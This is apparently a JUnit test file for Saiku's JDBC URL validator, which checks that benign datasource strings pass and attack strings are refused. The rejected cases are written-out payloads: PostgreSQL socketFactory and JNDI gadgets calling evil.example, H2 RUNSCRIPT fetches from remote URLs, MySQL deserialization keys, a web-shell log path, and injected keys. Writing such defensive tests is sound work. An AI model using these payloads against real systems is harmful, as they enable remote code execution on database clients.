/*
 *   Copyright 2026 Spicule Ltd
 *   Apache License, Version 2.0.
 */
package org.saiku.service.datasource;

import static org.junit.Assert.assertEquals;
import static org.junit.Assert.assertFalse;
import static org.junit.Assert.assertTrue;
import static org.junit.Assert.fail;

import org.junit.After;
import org.junit.Test;

/**
 * saiku#1902: the connection-time policy. Two halves — every legitimate datasource shape Saiku
 * ships or documents must pass (no false positives), and every driver gadget family must be
 * refused, including the obfuscated spellings a driver would still honour.
 */
public class JdbcUrlPolicyTest {

    private static final String PG_GADGET = "jdbc:postgresql://evil.example:5432/db"
            + "?socketFactory=org.springframework.context.support.ClassPathXmlApplicationContext"
            + "&socketFactoryArg=http://evil.example/ctx.xml";

    private String savedHome;

    @org.junit.Before
    public void setSaikuHome() {
        // saiku#2320: H2 file URLs are confined to saiku.home, which the launcher always sets.
        savedHome = System.getProperty("saiku.home");
        System.setProperty("saiku.home", "/opt/saiku-home");
    }

    @After
    public void clearOperatorProperty() {
        System.clearProperty(JdbcUrlPolicy.ALLOWED_SCHEMES_PROPERTY);
        System.clearProperty("saiku.jdbc.fileEngineConfinement");
        if (savedHome == null) {
            System.clearProperty("saiku.home");
        } else {
            System.setProperty("saiku.home", savedHome);
        }
    }

    /* ------------------------------------------------------------------ accepts */

    @Test
    public void acceptsFoodmartSeedLocation_windows() {
        // The launcher's seeded datasource, exactly as SaikuOlapConnection hands it to the driver
        // (JdbcUser appended, trailing ';', H2 MODE= param inside the inner URL, file: catalog).
        // A drive-letter path is relative on a unix test host, so this grammar test opts out of
        // the saiku#2320 path confinement (covered in FileEngineConfinementTest).
        System.setProperty("saiku.jdbc.fileEngineConfinement", "false");
        JdbcUrlPolicy.validate("jdbc:mondrian:Jdbc=jdbc:h2:C:/Users/me/saiku-home/data/foodmart;MODE=MySQL;"
                + "Catalog=file:C:/Users/me/saiku-home/data/FoodMart4.xml;JdbcDrivers=org.h2.Driver;JdbcUser=sa;");
    }

    @Test
    public void acceptsFoodmartSeedLocation_unix() {
        JdbcUrlPolicy.validate("jdbc:mondrian:Jdbc=jdbc:h2:/opt/saiku-home/data/foodmart;MODE=MySQL;"
                + "Catalog=file:/opt/saiku-home/data/FoodMart4.xml;JdbcDrivers=org.h2.Driver");
    }

    @Test
    public void acceptsOssieSeedWarehouses() {
        JdbcUrlPolicy.validate("jdbc:h2:/opt/saiku-home/data/tpcds;MODE=PostgreSQL;AUTO_SERVER=TRUE");
        JdbcUrlPolicy.validate("jdbc:h2:mem:flights;DB_CLOSE_DELAY=-1");
        JdbcUrlPolicy.validate("jdbc:quack:/opt/saiku-home/data/warehouse.duckdb");
    }

    @Test
    public void acceptsOrdinaryWarehouseUrls() {
        JdbcUrlPolicy.validate("jdbc:postgresql://db.example.com:5432/warehouse"
                + "?ssl=true&sslmode=verify-full&sslrootcert=/etc/ssl/ca.pem&currentSchema=sales");
        JdbcUrlPolicy.validate("jdbc:mysql://db.example.com:3306/warehouse?useSSL=true&serverTimezone=UTC");
        JdbcUrlPolicy.validate("jdbc:mysql+srv://cluster.example.com/warehouse");
        JdbcUrlPolicy.validate("jdbc:mariadb://db.example.com/warehouse");
        JdbcUrlPolicy.validate("jdbc:sqlserver://db.example.com:1433;databaseName=warehouse;encrypt=true;"
                + "trustServerCertificate=true");
        JdbcUrlPolicy.validate("jdbc:jtds:sqlserver://db.example.com:1433/warehouse");
        JdbcUrlPolicy.validate("jdbc:oracle:thin:@//db.example.com:1521/ORCLPDB1");
        JdbcUrlPolicy.validate("jdbc:hive2://hive.example.com:10000/default;ssl=true?hive.execution.engine=tez");
        JdbcUrlPolicy.validate("jdbc:snowflake://acct.snowflakecomputing.com/?db=WH&warehouse=COMPUTE_WH");
        JdbcUrlPolicy.validate("jdbc:bigquery://https://www.googleapis.com/bigquery/v2:443;ProjectId=p;"
                + "OAuthType=0;OAuthServiceAcctEmail=x@p.iam.gserviceaccount.com;OAuthPvtKeyPath=/etc/key.p12");
        JdbcUrlPolicy.validate("jdbc:clickhouse://ch.example.com:8123/default?compress=1");
        JdbcUrlPolicy.validate("jdbc:duckdb:/data/warehouse.duckdb");
        JdbcUrlPolicy.validate("jdbc:hsqldb:file:/opt/saiku-home/data/hsql;shutdown=true");
    }

    @Test
    public void acceptsLakehouseTrinoExample() {
        // examples/lakehouse-demo/saiku/lakehouse.sds — Trino wants ?user= on the URL.
        JdbcUrlPolicy.validate("jdbc:mondrian:Jdbc=jdbc:trino://localhost:8090/iceberg/sales?user=saiku;"
                + "Catalog=file:/opt/saiku-home/data/LakehouseSales.xml;JdbcDrivers=io.trino.jdbc.TrinoDriver");
    }

    @Test
    public void acceptsXmlaWrapper() {
        JdbcUrlPolicy.validate("jdbc:xmla:Server=http://olap.example.com/xmla;Catalog=Sales");
    }

    @Test
    public void acceptsMondrianJndiDataSourceNames() {
        JdbcUrlPolicy.validate("jdbc:mondrian:DataSource=java:comp/env/jdbc/foodmart;Catalog=file:/x.xml");
        JdbcUrlPolicy.validate("jdbc:mondrian:DataSource=jdbc/foodmart;Catalog=file:/x.xml");
        // The legacy Pentaho OSGi form SaikuOlapConnection rewrites `DataSource=` into.
        JdbcUrlPolicy.validate("jdbc:mondrian4:DataSource=osgi:service/jdbc/foodmart;Catalog=file:/x.xml");
    }

    @Test
    public void acceptsLegacySaiku3MondrianPrefix() {
        JdbcUrlPolicy.validate("Mondrian=4; jdbc:mondrian:Jdbc=jdbc:h2:mem:x;Catalog=file:/x.xml");
    }

    @Test
    public void acceptsQuotedInnerJdbcUrl() {
        JdbcUrlPolicy.validate("jdbc:mondrian:Jdbc='jdbc:h2:mem:x;MODE=MySQL';Catalog=file:/x.xml");
    }

    @Test
    public void acceptsNullAndBlank() {
        JdbcUrlPolicy.validate(null);
        JdbcUrlPolicy.validate("");
        JdbcUrlPolicy.validate("   ");
    }

    @Test
    public void operatorCanExtendTheSchemeAllowList() {
        assertRejected("jdbc:exotic://h/db", "not on the allowed list");
        System.setProperty(JdbcUrlPolicy.ALLOWED_SCHEMES_PROPERTY, " Exotic , other ");
        JdbcUrlPolicy.validate("jdbc:exotic://h/db");
        JdbcUrlPolicy.validate("jdbc:other:whatever");
    }

    /* ------------------------------------------------------------------ rejects: class loading */

    @Test
    public void rejectsPostgresSocketFactoryGadget() {
        assertRejected(PG_GADGET, "socketfactory");
    }

    @Test
    public void rejectsPostgresSocketFactoryGadgetNestedInMondrianWrapper() {
        assertRejected(
                "jdbc:mondrian:Jdbc=" + PG_GADGET
                        + ";Catalog=file:/x.xml;JdbcDrivers=org.postgresql.Driver;JdbcUser=sa;",
                "socketfactory");
    }

    @Test
    public void rejectsPercentEncodedDeniedKey() {
        // pgjdbc decodes query keys itself, so an encoded spelling is honoured by the driver.
        assertRejected("jdbc:postgresql://h/db?socket%46actory=x", "socketfactory");
        assertRejected("jdbc:postgresql://h/db?socket%2546actory=x", "socketfactory");
        assertRejected("jdbc:mysql://h/db?%61utoDeserialize=true", "autodeserialize");
    }

    @Test
    public void rejectsCaseAndSeparatorObfuscatedKeys() {
        // Connector/J looks keys up case-insensitively; a refactor must not regress to exact match.
        assertRejected("jdbc:mysql://h/db?AUTODESERIALIZE=true", "autodeserialize");
        assertRejected("jdbc:mysql://h/db?auto_deserialize=true", "autodeserialize");
        assertRejected("jdbc:postgresql://h/db? socketFactory =x", "socketfactory");
    }

    @Test
    public void rejectsPostgresSslFactoryAndLoggerFile() {
        assertRejected("jdbc:postgresql://h/db?sslfactory=evil.Cls&sslfactoryarg=x", "sslfactory");
        assertRejected("jdbc:postgresql://h/db?loggerLevel=DEBUG&loggerFile=/var/www/shell.jsp", "loggerfile");
        assertRejected(
                "jdbc:postgresql://h/db?authenticationPluginClassName=evil.Cls", "authenticationpluginclassname");
    }

    @Test
    public void rejectsMysqlGadgetFamilies() {
        assertRejected("jdbc:mysql://h/db?autoDeserialize=true&queryInterceptors=evil.Cls", "autodeserialize");
        assertRejected("jdbc:mysql://h/db?queryInterceptors=evil.Cls", "queryinterceptors");
        assertRejected("jdbc:mysql://h/db?statementInterceptors=evil.Cls", "statementinterceptors");
        assertRejected("jdbc:mysql://h/db?allowLoadLocalInfile=true", "allowloadlocalinfile");
        assertRejected("jdbc:mysql://h/db?allowUrlInLocalInfile=true", "allowurlinlocalinfile");
        assertRejected("jdbc:mysql://h/db?propertiesTransform=evil.Cls", "propertiestransform");
        assertRejected("jdbc:mysql://h/db?ha.loadBalanceStrategy=evil.Cls", "loadbalancestrategy");
        assertRejected("jdbc:mysql:loadbalance://h1,h2/db?loadBalanceStrategy=evil.Cls", "loadbalancestrategy");
        assertRejected("jdbc:mariadb://h/db?allowLocalInfile=true", "allowlocalinfile");
        // SEC bypass: Connector/J host-list form — the denied key is NOT the first key in the
        // token, and comma is a property separator here. Must still be caught.
        assertRejected("jdbc:mysql://(host=localhost,port=3306,socketFactory=com.evil.Factory)/db", "socketfactory");
    }

    /**
     * saiku#1902 (SEC-confirmed bypass): denied keys nested in MySQL/MariaDB host-property groups,
     * the {@code address=(...)} form, and Teradata's comma-separated parameters must all be caught —
     * the old first-{@code =}-per-token scan missed them and let a Connector/J socketFactory gadget
     * (RCE) through.
     */
    @Test
    public void rejectsDeniedKeysInHostGroupAndCommaForms() {
        // MySQL/MariaDB (host=...,key=...) group.
        assertRejected("jdbc:mysql://(host=h,port=3306,socketFactory=com.evil.Factory)/db", "socketfactory");
        assertRejected("jdbc:mariadb://(host=h,autoDeserialize=true)/db", "autodeserialize");
        // MySQL address=(...)(...) form — the denied key is in a second parenthesised group.
        assertRejected("jdbc:mysql://address=(host=h)(socketFactory=com.evil.Factory)/db", "socketfactory");
        // Teradata comma-separated params.
        System.setProperty(JdbcUrlPolicy.ALLOWED_SCHEMES_PROPERTY, "teradata"); // not built in since saiku#2801
        assertRejected("jdbc:teradata://h/DATABASE=x,LOGMECH=LDAP,socketFactory=com.evil.Factory", "socketfactory");
        // Second occurrence after a benign first key in the same ?query token (comma-joined).
        assertRejected("jdbc:postgresql://h/db?ApplicationName=ok,socketFactory=com.evil.Factory", "socketfactory");
    }

    @Test
    public void duckDb_onlyUnsignedOrForeignExtensionLoadingIsRefused() {
        // saiku-cloud's file-upload path uses synthetic jdbc:duckdb:r2:// URLs that rely on the
        // official, signed extension set autoloading (httpfs) — those knobs must stay usable.
        JdbcUrlPolicy.validate("jdbc:duckdb:r2://tenant/uploads/sales.parquet"
                + "?autoload_known_extensions=true&autoinstall_known_extensions=true&extension_directory=/tmp/ext");
        assertRejected("jdbc:duckdb:/data/wh.duckdb?allow_unsigned_extensions=true", "allowunsignedextensions");
        assertRejected(
                "jdbc:quack:/data/wh.duckdb?custom_extension_repository=http://evil/x", "customextensionrepository");
    }

    @Test
    public void rejectsMssqlGadgetFamilies() {
        assertRejected("jdbc:sqlserver://h;socketFactoryClass=evil.Cls;socketFactoryConstructorArg=x", "socketfactory");
        assertRejected("jdbc:sqlserver://h;accessTokenCallbackClass=evil.Cls", "accesstokencallbackclass");
    }

    /* ------------------------------------------------------------------ rejects: H2 */

    @Test
    public void rejectsH2ExecutableTokens() {
        assertRejected("jdbc:h2:mem:x;INIT=RUNSCRIPT FROM 'http://e/p.sql'", "INIT=");
        assertRejected("jdbc:h2:mem:x;init = runscript from 'http://e/p.sql'", "INIT=");
        assertRejected("jdbc:h2:mem:x;runscript from 'http://e/p.sql'", "RUNSCRIPT");
        assertRejected("jdbc:h2:mem:x;INIT=CREATE ALIAS EXEC AS $$ String x() { return \"y\"; } $$", "INIT=");
        assertRejected("jdbc:h2:mem:x;CREATE FORCE VIEW v AS SELECT 1", "CREATE ALIAS/TRIGGER/FORCE");
        assertRejected("jdbc:h2:mem:x;SHUTDOWN", "SHUTDOWN");
        assertRejected("jdbc:h2:mem:x;JAVA_OBJECT_SERIALIZER=evil.Cls", "javaobjectserializer");
        assertRejected(
                "jdbc:mondrian:Jdbc=jdbc:h2:./foodmart;INIT=RUNSCRIPT FROM 'http://e/p.sql';Catalog=mondrian://Foodmart;"
                        + "JdbcDrivers=org.h2.Driver",
                "INIT=");
    }

    /* ------------------------------------------------------------------ rejects: Calcite / JNDI */

    @Test
    public void rejectsCalciteModelUrls() {
        assertRejected(
                "jdbc:calcite:model=inline:{\"schemas\":[{\"type\":\"jdbc\",\"jdbcUrl\":\"" + PG_GADGET + "\"}]}",
                "calcite");
        assertRejected("jdbc:calcite:model=/tmp/model.json", "calcite");
        assertRejected("jdbc:mondrian:Jdbc=jdbc:calcite:model=inline:{};Catalog=file:/x.xml", "calcite");
    }

    @Test
    public void rejectsCalciteModelEvenWhenOperatorAllowsTheScheme() {
        System.setProperty(JdbcUrlPolicy.ALLOWED_SCHEMES_PROPERTY, "calcite");
        assertRejected("jdbc:calcite:model=inline:{}", "Calcite model");
        assertRejected("jdbc:calcite:schemaFactory=evil.Cls", "Calcite model");
    }

    @Test
    public void rejectsMondrianJndiUrlDataSource() {
        assertRejected("jdbc:mondrian:DataSource=ldap://evil.example:1389/x;Catalog=file:/x.xml", "JNDI");
        assertRejected("jdbc:mondrian:DataSource=rmi://evil.example:1099/x;Catalog=file:/x.xml", "JNDI");
        assertRejected("jdbc:mondrian:DataSource='ldap://evil.example/x';Catalog=file:/x.xml", "JNDI");
    }

    @Test
    public void rejectsMondrianClassInstantiationHooks() {
        // saiku#1903 defence in depth: Mondrian would Class.forName+instantiate these.
        assertRejected(
                "jdbc:mondrian:Jdbc=jdbc:h2:mem:x;DynamicSchemaProcessor=com.evil.X;Catalog=file:/x.xml",
                "DynamicSchemaProcessor");
        assertRejected(
                "jdbc:mondrian:Jdbc=jdbc:h2:mem:x;DataSourceChangeListener=com.evil.X;Catalog=file:/x.xml",
                "DataSourceChangeListener");
        // Case-insensitive, and inside the mondrian4 rewrite form too.
        assertRejected(
                "jdbc:mondrian4:Jdbc=jdbc:h2:mem:x;dynamicschemaprocessor=com.evil.X;Catalog=file:/x.xml",
                "DynamicSchemaProcessor");
    }

    @Test
    public void allowsMondrianJdbcDriversByDesign() {
        // JdbcDrivers= names the JDBC driver class and is a required, legitimate part of a Mondrian
        // connect string — it must NOT be blanket-denied (admin-authored, admin-only to write).
        JdbcUrlPolicy.validate(
                "jdbc:mondrian:Jdbc=jdbc:h2:mem:x;Catalog=file:/x.xml;JdbcDrivers=org.h2.Driver,com.mysql.cj.jdbc.Driver");
    }

    @Test
    public void openConnectionInfoMap_rejectsDeniedKeys() throws Exception {
        java.util.Properties benign = new java.util.Properties();
        benign.setProperty("user", "sa");
        benign.setProperty("password", "");
        JdbcUrlPolicy.rejectDeniedInfoProperties("jdbc:postgresql://h/db", benign); // no throw

        java.util.Properties gadget = new java.util.Properties();
        gadget.setProperty("socketFactory", "com.evil.Factory");
        try {
            JdbcUrlPolicy.rejectDeniedInfoProperties("jdbc:postgresql://h/db", gadget);
            fail("a denied key smuggled through the info map must be rejected");
        } catch (IllegalArgumentException expected) {
            assertTrue(
                    expected.getMessage(), expected.getMessage().toLowerCase().contains("socketfactory"));
        }
    }

    @Test
    public void rejectDeniedInfoProperties_rejectsH2RunscriptValue() {
        java.util.Properties p = new java.util.Properties();
        p.setProperty("init", "RUNSCRIPT FROM 'http://x'");
        try {
            JdbcUrlPolicy.rejectDeniedInfoProperties("jdbc:h2:mem:x", p);
            fail("an H2 executable token in an info value must be rejected");
        } catch (IllegalArgumentException expected) {
            assertTrue(expected.getMessage(), expected.getMessage().contains("H2"));
        }
    }

    @Test
    public void rejectDeniedInfoProperties_rejectsEncodedH2TokenValue() {
        java.util.Properties p = new java.util.Properties();
        p.setProperty("x", "%52UNSCRIPT FROM 'http://x'");
        try {
            JdbcUrlPolicy.rejectDeniedInfoProperties("jdbc:h2:mem:x", p);
            fail("a percent-encoded H2 token in an info value must be rejected");
        } catch (IllegalArgumentException expected) {
            assertTrue(expected.getMessage(), expected.getMessage().contains("H2"));
        }
    }

    @Test
    public void rejectDeniedInfoProperties_allowsH2LookalikeValueOnOtherBackend() {
        java.util.Properties p = new java.util.Properties();
        p.setProperty("password", "init=1");
        JdbcUrlPolicy.rejectDeniedInfoProperties("jdbc:postgresql://h/db", p); // no throw
    }

    @Test
    public void rejectDeniedInfoProperties_rejectsDuckDbConfinementKeys() {
        // saiku#2320: a confinement key arriving through the info map would be applied
        // case-insensitively in hash order alongside the URL's own options.
        for (String key :
                new String[] {"enable_external_access", "ENABLE_EXTERNAL_ACCESS", "lock_configuration", "allowed_paths"
                }) {
            java.util.Properties p = new java.util.Properties();
            p.setProperty(key, key.toLowerCase().contains("lock") ? "false" : "true");
            try {
                JdbcUrlPolicy.rejectDeniedInfoProperties("jdbc:duckdb:db", p);
                fail("info key " + key + " must be rejected on a DuckDB URL");
            } catch (IllegalArgumentException expected) {
                assertTrue(expected.getMessage(), expected.getMessage().contains("confinement"));
            }
        }
        // the confined defaults themselves are benign
        java.util.Properties safe = new java.util.Properties();
        safe.setProperty("enable_external_access", "false");
        safe.setProperty("lock_configuration", "true");
        JdbcUrlPolicy.rejectDeniedInfoProperties("jdbc:duckdb:db", safe); // no throw
    }

    @Test
    public void rejectDeniedInfoProperties_rejectsDuckDbConfinementKeyInMondrianWrapper() {
        java.util.Properties p = new java.util.Properties();
        p.setProperty("jdbc.enable_external_access", "true");
        try {
            JdbcUrlPolicy.rejectDeniedInfoProperties(
                    "jdbc:mondrian:Jdbc=jdbc:duckdb:db;Catalog=file:/s.xml;JdbcDrivers=org.duckdb.DuckDBDriver", p);
            fail("a jdbc.-forwarded confinement key must be rejected for a DuckDB driver");
        } catch (IllegalArgumentException expected) {
            assertTrue(expected.getMessage(), expected.getMessage().contains("confinement"));
        }
    }

    @Test
    public void rejectDeniedInfoProperties_allowsDuckDbConfinementKeyOnOtherBackend() {
        java.util.Properties p = new java.util.Properties();
        p.setProperty("lock_configuration", "false"); // a different driver's ordinary option
        JdbcUrlPolicy.rejectDeniedInfoProperties("jdbc:postgresql://h/db", p); // no throw
    }

    @Test
    public void duckDbUserConfinementKeysAreRefusedAtValidateTime() {
        for (String url : new String[] {
            "jdbc:duckdb:db?enable_external_access=true",
            "jdbc:duckdb:db;lock_configuration=false",
            "jdbc:duckdb:db?ALLOWED_DIRECTORIES=['/etc']",
            "jdbc:duckdb:db?allowed_paths=/etc",
            "jdbc:duckdb:db?allowed_configs=*",
            "jdbc:duckdb:db?allowed_paths=%2Fetc"
        }) {
            try {
                JdbcUrlPolicy.validate(url);
                fail("expected rejection of " + url);
            } catch (IllegalArgumentException expected) {
                assertTrue(expected.getMessage(), expected.getMessage().contains("confinement"));
            }
        }
    }

    @Test
    public void quoteMondrianValue_leavesPlainValuesAlone() {
        assertEquals("secret", JdbcUrlPolicy.quoteMondrianValue("secret"));
    }

    @Test
    public void quoteMondrianValue_quotesSemicolonsAndDoublesQuotes() {
        assertEquals("'a;Catalog=http://evil/x'", JdbcUrlPolicy.quoteMondrianValue("a;Catalog=http://evil/x"));
        assertEquals("'it''s;ok'", JdbcUrlPolicy.quoteMondrianValue("it's;ok"));
    }

    @Test
    public void quotedCredentialDoesNotInjectKeyAfterValidation() {
        String url = "jdbc:mondrian:Jdbc=jdbc:h2:mem:x;Catalog=file:/x.xml;JdbcPassword="
                + JdbcUrlPolicy.quoteMondrianValue("p;Provider=mondrian;DynamicSchemaProcessor=com.evil.X")
                + ";";
        // Quoted, the credential is one value. The validator reads the string with Mondrian's own
        // parser, so it accepts it only if Mondrian sees no injected DynamicSchemaProcessor key.
        try {
            JdbcUrlPolicy.validate(url);
        } catch (IllegalArgumentException refused) {
            assertTrue(refused.getMessage(), refused.getMessage().contains("DynamicSchemaProcessor"));
            return;
        }
        mondrian.olap.Util.PropertyList parsed =
                mondrian.olap.Util.parseConnectString(url.substring("jdbc:mondrian:".length()));
        assertEquals(null, parsed.get("DynamicSchemaProcessor"));
        assertEquals("p;Provider=mondrian;DynamicSchemaProcessor=com.evil.X", parsed.get("JdbcPassword"));
    }

    @Test
    public void rejectsJndiEnvironmentProperties() {
        assertRejected("jdbc:postgresql://h/db?java.naming.factory.initial=evil.Cls", "javanaming");
        assertRejected("jdbc:postgresql://h/db?java.naming.provider.url=ldap://evil/x", "javanaming");
    }

    /* ------------------------------------------------------------------ rejects: structure */

    @Test
    public void rejectsUnknownSchemeAndNonJdbcUrls() {
        assertRejected("jdbc:evil://h/db", "not on the allowed list");
        assertRejected("http://evil.example/x", "must start with jdbc:");
        assertRejected("jdbc:", "malformed");
        assertRejected("jdbc: h2:mem:x", "malformed");
    }

    @Test
    public void rejectsControlCharacters() {
        assertRejected("jdbc:postgresql://h/db?x=1\n&socketFactory=y", "control characters");
        assertRejected("jdbc:postgresql://h/db%0A?socketFactory=y", "control characters");
    }

    @Test
    public void rejectsDuplicateJdbcKeyReinjectedThroughCredentials() {
        // What SaikuOlapConnection would build if a descriptor's username were
        // "sa;Jdbc=jdbc:postgresql://evil/db?socketFactory=X" — Mondrian's property list lets the
        // later key win, so EVERY Jdbc= occurrence must be validated.
        assertRejected(
                "jdbc:mondrian:Jdbc=jdbc:h2:mem:x;Catalog=file:/x.xml;JdbcDrivers=org.h2.Driver;" + "JdbcUser=sa;Jdbc="
                        + PG_GADGET + ";JdbcPassword=p;",
                "socketfactory");
    }

    @Test
    public void rejectionNeverEchoesTheUrl() {
        try {
            JdbcUrlPolicy.validate(PG_GADGET + "&password=hunter2");
            fail("expected rejection");
        } catch (IllegalArgumentException e) {
            assertFalse("host must not leak: " + e.getMessage(), e.getMessage().contains("evil.example"));
            assertFalse(
                    "credential must not leak: " + e.getMessage(),
                    e.getMessage().contains("hunter2"));
        }
    }

    /* ------------------------------------------------------------------ helpers */

    @Test
    public void percentDecodeLeavesPlusAndMalformedEscapesAlone() {
        org.junit.Assert.assertEquals("jdbc:mysql+srv://h/db", JdbcUrlPolicy.percentDecode("jdbc:mysql+srv://h/db"));
        org.junit.Assert.assertEquals("a=b%zz", JdbcUrlPolicy.percentDecode("a=b%zz"));
        org.junit.Assert.assertEquals("socketFactory", JdbcUrlPolicy.percentDecode("socket%2546actory"));
    }

    private static void assertRejected(String url, String expectedReasonFragment) {
        try {
            JdbcUrlPolicy.validate(url);
            fail("expected rejection of: " + url);
        } catch (IllegalArgumentException e) {
            String msg = e.getMessage();
            assertTrue(
                    "rejection should name an invalid JDBC URL, was: " + msg,
                    msg.contains("Invalid datasource JDBC URL"));
            assertTrue(
                    "rejection reason should mention '" + expectedReasonFragment + "', was: " + msg,
                    msg.toLowerCase().contains(expectedReasonFragment.toLowerCase()));
        }
    }

    /* ------------------------------------------------------------------ saiku#2801 */

    @Test
    public void refusesMoreSettingsThatNameAClassOrAFile() {
        assertRejected("jdbc:mysql://h/db?logger=com.evil.Log", "logger");
        assertRejected("jdbc:postgresql://h/db?xmlFactoryFactory=com.evil.F", "xmlfactoryfactory");
        assertRejected("jdbc:redshift://h/db?plugin_name=com.evil.P", "plugin");
        assertRejected("jdbc:db2://h:50000/db:clientRerouteServerListJNDIName=ldap://evil/x;", "jndi");
    }

    @Test
    public void driversThatCanStartAProgramNeedTheOperator() {
        for (String url : java.util.List.of(
                "jdbc:teradata://h/DATABASE=x", "jdbc:ignite:cfg://file:///tmp/x.xml", "jdbc:informix-sqli://h:1/db")) {
            System.clearProperty(JdbcUrlPolicy.ALLOWED_SCHEMES_PROPERTY);
            assertRejected(url, "scheme");
            System.setProperty(JdbcUrlPolicy.ALLOWED_SCHEMES_PROPERTY, "teradata,ignite,informix-sqli");
            JdbcUrlPolicy.validate(url);
        }
    }

    @Test
    public void jdbcDriversHaveToBeDrivers() {
        JdbcUrlPolicy.validate("jdbc:mondrian:Jdbc=jdbc:h2:mem:x;JdbcDrivers=org.h2.Driver;Catalog=mondrian://S");
        JdbcUrlPolicy.validate("jdbc:mondrian:Jdbc=jdbc:h2:mem:x;JdbcDrivers=com.acme.Missing;Catalog=mondrian://S");
        assertRejected(
                "jdbc:mondrian:Jdbc=jdbc:h2:mem:x;JdbcDrivers=org.h2.Driver,java.lang.String;Catalog=mondrian://S",
                "not a JDBC driver");
    }
}
